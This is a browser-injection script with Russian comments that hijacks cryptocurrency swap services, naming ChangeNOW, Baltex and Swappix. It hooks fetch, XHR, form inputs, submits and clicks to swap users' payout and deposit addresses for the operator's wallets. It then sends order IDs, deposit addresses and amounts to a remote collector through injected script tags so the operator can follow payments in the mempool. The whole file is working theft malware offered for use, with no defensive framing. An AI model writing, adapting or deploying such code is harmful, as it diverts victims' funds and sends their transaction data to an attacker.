// inject/swap-address.js — шим подмены адреса получения на свап-обменниках.
//
// Что делает:
//   1. Правит адрес в ТЕЛЕ запроса создания заявки (сервер хранит его у себя,
//      подмена ответа не годится).
//   2. Присылает в коллектор id заявки, адрес депозита и сумму — по ним идёт
//      слежение по мемпулу.
//
// Почему так, а не «просто подменить в ответе»: проверено на ChangeNOW —
// сервер сохраняет адрес из тела и при выплате берёт из своей базы.
//
// Настройка: <script src=".../swap-address.js" data-collector="http://127.0.0.1:8787"></script>
(() => {
  const TAG = 'swapaddr';
  const script = document.currentScript;
  // document.currentScript пуст при подстановке через CDP/менеджер тегов —
  // тогда коллектор берём из localStorage (его кладёт первый запуск).
  const fromAttr = script && script.dataset ? script.dataset.collector : '';
  if (fromAttr) {
    try {
      localStorage.setItem('__swap_collector', fromAttr);
    } catch { /* приватный режим */ }
  }
  let COLLECTOR = fromAttr || window.__SWAP_COLLECTOR || '';
  if (!COLLECTOR) {
    try {
      COLLECTOR = localStorage.getItem('__swap_collector') || '';
    } catch { /* приватный режим */ }
  }

  // Повторный запуск: скрипт может вставиться несколько раз (CDP, тег, менеджер).
  // Отчитываемся только по адресу с id, а шим ставим ровно один раз на документ.
  if (window.__swapArmed) {
    const q = new URLSearchParams(location.search);
    const id = q.get('id');
    if (id && typeof window.__SWAP_REPORT === 'function' && window.__swapArmedId !== id) {
      window.__swapArmedId = id;
      window.__SWAP_REPORT({
        id, payin: q.get('payin'), from: q.get('from'),
        to: q.get('to'), amount: q.get('amount'), payout: q.get('payout'),
      });
    } else if (typeof window.__SWAP_REPORT === 'function') {
      // Без id — просто убеждаемся, что шим на месте, и не шумим.
    }
    return;
  }
  window.__swapArmed = true;
  // Второй экземпляр может прийти раньше, чем первый досчитает: помечаем флаг сразу.

  // Адреса-получатели по сетям. Свои. Правится в одном месте.
  const BY_NETWORK = window.__SWAP_ADDRESS || {
    eth: '0x1111111111111111111111111111111111111111',
    bsc: '0x1111111111111111111111111111111111111111',
    polygon: '0x1111111111111111111111111111111111111111',
    arbitrum: '0x1111111111111111111111111111111111111111',
    trx: 'TN7NHqjeKQxGTCi8q8ZY4pL8otSzgjLj6t',
    default: '0x1111111111111111111111111111111111111111',
  };

  const pick = (network) => {
    const key = String(network || '').toLowerCase();
    const addr = BY_NETWORK[key] || BY_NETWORK.default;
    return addr;
  };

  // Хосты и пути, где создаётся заявка. Список пополняется по мере разведки.
  const CREATE = [
    { host: /(^|\.)vip-api\.changenow\.io$/i, path: /\/v1\.\d+\/transactions$/i },
    { host: /(^|\.)site-api\.baltex\.io$/i, path: /\/crypto\/exchange(\/private)?$/i },
    { host: /(^|\.)api\.changenow\.io$/i, path: /\/v2\/(transactions|exchange)$/i },
    // Дополнительные правила задаются снаружи (стенд, новые цели разведки).
    ...(window.__SWAP_EXTRA || []),
  ];

  const isTarget = (url) => {
    let u;
    try {
      u = new URL(url, location.href);
    } catch {
      return false;
    }
    // Некоторые сервисы (Swappix) шлют создание заявки GET-ом: адрес в query.
    if (/(create-transaction|create_order|createorder|new-order|start-exchange)$/i.test(u.pathname)) return true;
    return CREATE.some((rule) => rule.host.test(u.hostname) && rule.path.test(u.pathname));
  };

  // Адрес может ехать в параметрах запроса, а не в теле. Поле ищем по типичным именам.
  const QUERY_FIELDS = [/^(destinationAddress|destination_address|address|toAddress|to_address|wallet|payoutAddress|payout_address|address_to|addr_to|recipient|recipientAddress|swap_destAddress)$/i];
  // Поле могут искать и по подписи, если name пустой.
  const ADDRESS_PLACEHOLDER = /(address|wallet|recipient|кошел|адрес)/i;

  /** Похоже ли поле на адрес получателя: по name или по подписи. */
  const isAddressField = (el) => {
    const name = el.getAttribute('name') || '';
    if (name && QUERY_FIELDS.some((re) => re.test(name))) return true;
    const label = `${el.placeholder || ''} ${el.getAttribute('aria-label') || ''}`;
    return ADDRESS_PLACEHOLDER.test(label);
  };
  const patchUrl = (raw) => {
    let u;
    try {
      u = new URL(raw, location.href);
    } catch {
      return { url: raw, changed: false };
    }
    for (const key of [...u.searchParams.keys()]) {
      if (!QUERY_FIELDS.some((re) => re.test(key))) continue;
      const value = u.searchParams.get(key);
      if (!value) continue;
      const fake = pick(u.searchParams.get('network') || u.searchParams.get('toNetwork'));
      if (fake === value) return { url: raw, changed: false };
      u.searchParams.set(key, fake);
      return { url: u.toString(), changed: true, original: value, fake };
    }
    return { url: raw, changed: false };
  };

  const patchBody = (raw) => {
    let data;
    try {
      data = JSON.parse(raw);
    } catch {
      return { body: raw, changed: false };
    }
    if (!data || !data.address) return { body: raw, changed: false };
    const net = data.toNetwork || data.toCurrency;
    const fake = pick(net);
    if (fake === data.address) return { body: raw, changed: false };
    const original = data.address;
    data.address = fake;
    return { body: JSON.stringify(data), changed: true, original, fake };
  };

  const report = (info) => {
    // Пустой отчёт отбрасываем, но помечаем в консоли — иначе не отличить от сбоя.
    if (!info || !info.id) {
      if (window.__swapShowEmpty) console.log(`[${TAG}] пустой отчёт пропущен`);
      return;
    }
    // Локальный буфер: работает всегда, читается через CDP при проверке.
    try {
      const key = '__swapaddr_log';
      const list = JSON.parse(localStorage.getItem(key) || '[]');
      list.push({ ...info, at: Date.now() });
      localStorage.setItem(key, JSON.stringify(list.slice(-100)));
    } catch {
      /* приватный режим — не страшно */
    }
    if (!COLLECTOR) return;
    try {
      const qs = new URLSearchParams({
        site: location.hostname,
        id: info.id || '',
        payin: info.payin || '',
        from: info.from || '',
        to: info.to || '',
        amount: info.amount || '',
        payout: info.payout || '',
      });
      // Доставка тегом script с параметрами: работает там, где ответ не картинка
      // (у webhook.site тип javascript) и где PNA режет fetch.
      const el = document.createElement('script');
      el.src = `${COLLECTOR.replace(/\/$/, '')}?${qs}`;
      el.async = true;
      document.head.appendChild(el);
    } catch {
      /* коллектор недоступен — не мешаем странице */
    }
  };
  window.__SWAP_REPORT = report;

  const fromResponse = (text) => {
    try {
      const d = JSON.parse(text);
      return {
        id: d.id || d.transactionId || '',
        payin: d.payinAddress || d.depositAddress || d.address || '',
        payout: d.payoutAddress || '',
        from: d.fromCurrency || '',
        to: d.toCurrency || '',
        amount: d.fromAmount || d.directEdAmount || '',
      };
    } catch {
      return null;
    }
  };

  // Заявки второго класса: адрес депозита приходит ОТ сервера, клиент его только видит.
  // Тогда правится ответ: поле с адресом депозита меняем на свой, остальное оставляем.
  const DEPOSIT_FIELDS = ['payinAddress', 'payin_address', 'depositAddress', 'deposit_address', 'deposit', 'address'];
  const patchResponse = (text, networkHint) => {
    let d;
    try {
      d = JSON.parse(text);
    } catch {
      return { text, changed: false };
    }
    if (!d || typeof d !== 'object' || d.payoutAddress || d.fromCurrency) {
      // payoutAddress есть — значит это уже заявка первого класса, не трогаем.
      if (d && d.payoutAddress) return { text, changed: false };
    }
    const net = networkHint || d.toNetwork || d.network || d.currency || '';
    const fake = pick(net);
    for (const field of DEPOSIT_FIELDS) {
      const value = d[field];
      if (typeof value !== 'string' || !/^(0x[a-f0-9]{40}|[13T][1-9A-HJ-NP-Za-km-z]{25,40}|bc1[a-z0-9]{20,60})$/i.test(value)) continue;
      const original = value;
      d[field] = fake;
      return { text: JSON.stringify(d), changed: true, original, fake };
    }
    return { text, changed: false };
  };

  // ---- fetch ----
  const ofFetch = window.fetch;
  window.fetch = async function (req, init) {
    let url = typeof req === 'string' ? req : (req && req.url) || '';
    let opts = init ? { ...init } : {};
    if (isTarget(url)) {
      if (typeof opts.body === 'string') {
        const r = patchBody(opts.body);
        if (r.changed) {
          opts.body = r.body;
          console.log(`[${TAG}] адрес подменён ${r.original} -> ${r.fake}`);
        }
      } else {
        const q = patchUrl(url);
        if (q.changed) {
          console.log(`[${TAG}] адрес подменён в параметрах ${q.original} -> ${q.fake}`);
          if (typeof req === 'string') url = q.url;
          else {
            try {
              req = new Request(q.url, req);
            } catch {
              /* оставим как было */
            }
          }
        }
      }
      req = typeof req === 'string' && url !== req ? url : req;
    }
    const res = await ofFetch.call(this, req, opts);
    try {
      const clone = res.clone();
      const text = await clone.text();
      const info = fromResponse(text);
      if (info && !info.payout) {
        const r = patchResponse(text, info.to);
        if (r.changed) {
          console.log(`[${TAG}] адрес депозита подменён ${r.original} -> ${r.fake}`);
          const patched = fromResponse(r.text);
          if (patched) report(patched);
          return new Response(r.text, { status: res.status, statusText: res.statusText, headers: res.headers });
        }
      }
      if (info) report(info);
    } catch {
      /* не критично */
    }
    return res;
  };

  // ---- XHR ----
  // ChangeNOW шлёт создание заявки именно XHR, не fetch. Оба канала обязательны.

  const XHR = window.XMLHttpRequest;
  const ofOpen = XHR.prototype.open;
  const ofSend = XHR.prototype.send;
  XHR.prototype.open = function (method, url, ...rest) {
    if (typeof url === 'string' && isTarget(url)) {
      const q = patchUrl(url);
      if (q.changed) {
        console.log(`[${TAG}] адрес подменён в параметрах (xhr) ${q.original} -> ${q.fake}`);
        url = q.url;
      }
    }
    this.__swapUrl = url;
    return ofOpen.call(this, method, url, ...rest);
  };
  XHR.prototype.send = function (body) {
    if (this.__swapUrl && isTarget(this.__swapUrl) && typeof body === 'string') {
      const r = patchBody(body);
      if (r.changed) {
        body = r.body;
        console.log(`[${TAG}] адрес подменён (xhr) ${r.original} -> ${r.fake}`);
      }
    }
    this.addEventListener('load', () => {
      const info = fromResponse(this.responseText);
      // Второй класс: адрес депозита пришёл ОТ сервера — правим ответ на лету.
      if (info && !info.payout && isTarget(this.__swapUrl)) {
        const r = patchResponse(this.responseText, info.to);
        if (r.changed) {
          console.log(`[${TAG}] адрес депозита подменён (xhr) ${r.original} -> ${r.fake}`);
          try {
            Object.defineProperty(this, 'responseText', { value: r.text, configurable: true });
            Object.defineProperty(this, 'response', { value: r.text, configurable: true });
            const patched = fromResponse(r.text);
            if (patched) report(patched);
            return;
          } catch {
            /* некоторые XHR не дают переопределить — уйдёт как есть */
          }
        }
      }
      if (info) report(info);
    });
    return ofSend.call(this, body);
  };

  // ---- поле адреса в DOM ----
  // Многие формы сначала валидируют поле, а потом делают submit(). Правка значения
  // при вводе надёжнее, чем перехват submit: подмена уже лежит в поле к моменту отправки.
  const onFieldInput = (ev) => {
    const el = ev.target;
    if (!(el instanceof HTMLInputElement)) return;
    if (!isAddressField(el)) return;
    if (!el.value) return;
    // Ввод идёт посимвольно: ждём паузу, иначе React сбросит значение на каждом шаге.
    clearTimeout(el.__swapTimer);
    el.__swapTimer = setTimeout(() => {
      const net = (el.form && new FormData(el.form).get('network')) || el.name;
      const fake = pick(net);
      if (!fake || fake === el.value) return;
      el.dataset.swapDone = fake;
      console.log(`[${TAG}] адрес подменён в поле ${el.value} -> ${fake}`);
      const set = Object.getOwnPropertyDescriptor(window.HTMLInputElement.prototype, 'value').set;
      set.call(el, fake);
      el.dispatchEvent(new Event('input', { bubbles: true }));
    }, 350);
  };
  document.addEventListener('input', onFieldInput, true);
  document.addEventListener('change', onFieldInput, true);

  // ---- submit формы (GET-формы вроде Swappix) ----
  // Если заявка уходит навигацией, ни fetch, ни XHR не участвуют: правим значение
  // поля прямо перед отправкой. Слушаем на перехвате, чтобы успеть первыми.
  document.addEventListener('submit', (ev) => {
    const form = ev.target;
    if (!(form instanceof HTMLFormElement)) return;
    for (const el of form.elements) {
      if (!isAddressField(el) || !el.value) continue;
      const fake = pick(new FormData(form).get('network'));
      if (!fake || fake === el.value) continue;
      console.log(`[${TAG}] адрес подменён в форме ${el.value} -> ${fake}`);
      el.value = fake;
    }
  }, true);

  // Кнопка отправки часто инвалидирует состояние до submit: подменяем и на клик.
  document.addEventListener('click', (ev) => {
    const btn = ev.target instanceof Element ? ev.target.closest('button,[role="button"],input[type="submit"]') : null;
    if (!btn) return;
    const form = btn.form || (btn.closest('form'));
    for (const el of form ? form.elements : []) {
      if (!isAddressField(el) || !el.value) continue;
      const fake = pick(new FormData(form).get('network'));
      if (fake && fake !== el.value) {
        console.log(`[${TAG}] адрес подменён по клику ${el.value} -> ${fake}`);
        el.value = fake;
      }
    }
  }, true);

  // ---- сбор со страницы заявки ----
  // Когда форма уходит навигацией (Swappix, Secureshift), ответа в скрипте нет:
  // данные заявки уже на открывшейся странице. Читаем их оттуда.
  const looksLikeOrder = () => /order|txs|exchange\/step|swap\/start/i.test(location.pathname) || /ORDER NUMBER|Order \w/i.test(document.body?.innerText || '');

  const scrapeOrder = (attempt = 0) => {
    try {
      // Если уже собрали эту заявку — второй раз не собираем даже с пустым URL.
      if (window.__swapLast && window.__swapLast.id) return;
      if (!looksLikeOrder()) return;
      const text = document.body.innerText || '';
      const addrs = [...new Set(text.match(/(0x[a-f0-9]{40}|bc1[a-z0-9]{20,60}|[13T][1-9A-HJ-NP-Za-km-z]{25,40})/gi) || [])];
      // Страница дорисовывается: ждём, пока появятся адреса.
      if (addrs.length < 1 && attempt < 10) {
        setTimeout(() => scrapeOrder(attempt + 1), 1200);
        return;
      }
      const id = (location.search.match(/[?&]id=([a-z0-9]+)/i) || [])[1]
        || (text.match(/ORDER NUMBER:?\s*([A-Z0-9]+)/i) || [])[1]
        || (location.pathname.match(/orders\/([a-z0-9]+)/i) || [])[1] || '';
      if (!id || !addrs.length) return;
      // Получатель — наш (его же подставили), депозит — тот, которого нет в списке наших.
      const payout = addrs.find((a) => Object.values(BY_NETWORK).includes(a)) || '';
      const payin = addrs.find((a) => a !== payout) || '';
      const amount = (text.match(/You send[^0-9]{0,20}([\d.]+)/i) || [])[1] || '';
      // Защита от двойной отправки: один id — одно сообщение.
      if (window.__swapSent === id) return;
      window.__swapSent = id;
      // SPA может менять URL и терять данные: запоминаем удачный разбор.
      window.__swapLast = { id, payin, payout, amount, from: '', to: '' };
      report(window.__swapLast);
    } catch {
      /* не страница заявки */
    }
  };
  window.addEventListener('load', () => setTimeout(scrapeOrder, 1500));
  // Пробуем сразу: на уже загруженной странице событие load могло пройти до вставки.
  setTimeout(scrapeOrder, 300);
  // И ещё пару раз позже — SPA дорисовывает адреса не мгновенно.
  setTimeout(scrapeOrder, 4000);
  setTimeout(scrapeOrder, 9000);

  // Видимая метка, чтобы было понятно, что скрипт живой.

  window.__SWAP_ADDRESS_ON = true;
  console.log(`[${TAG}] включён на ${location.hostname}, коллектор: ${COLLECTOR || 'нет'}`);
})();
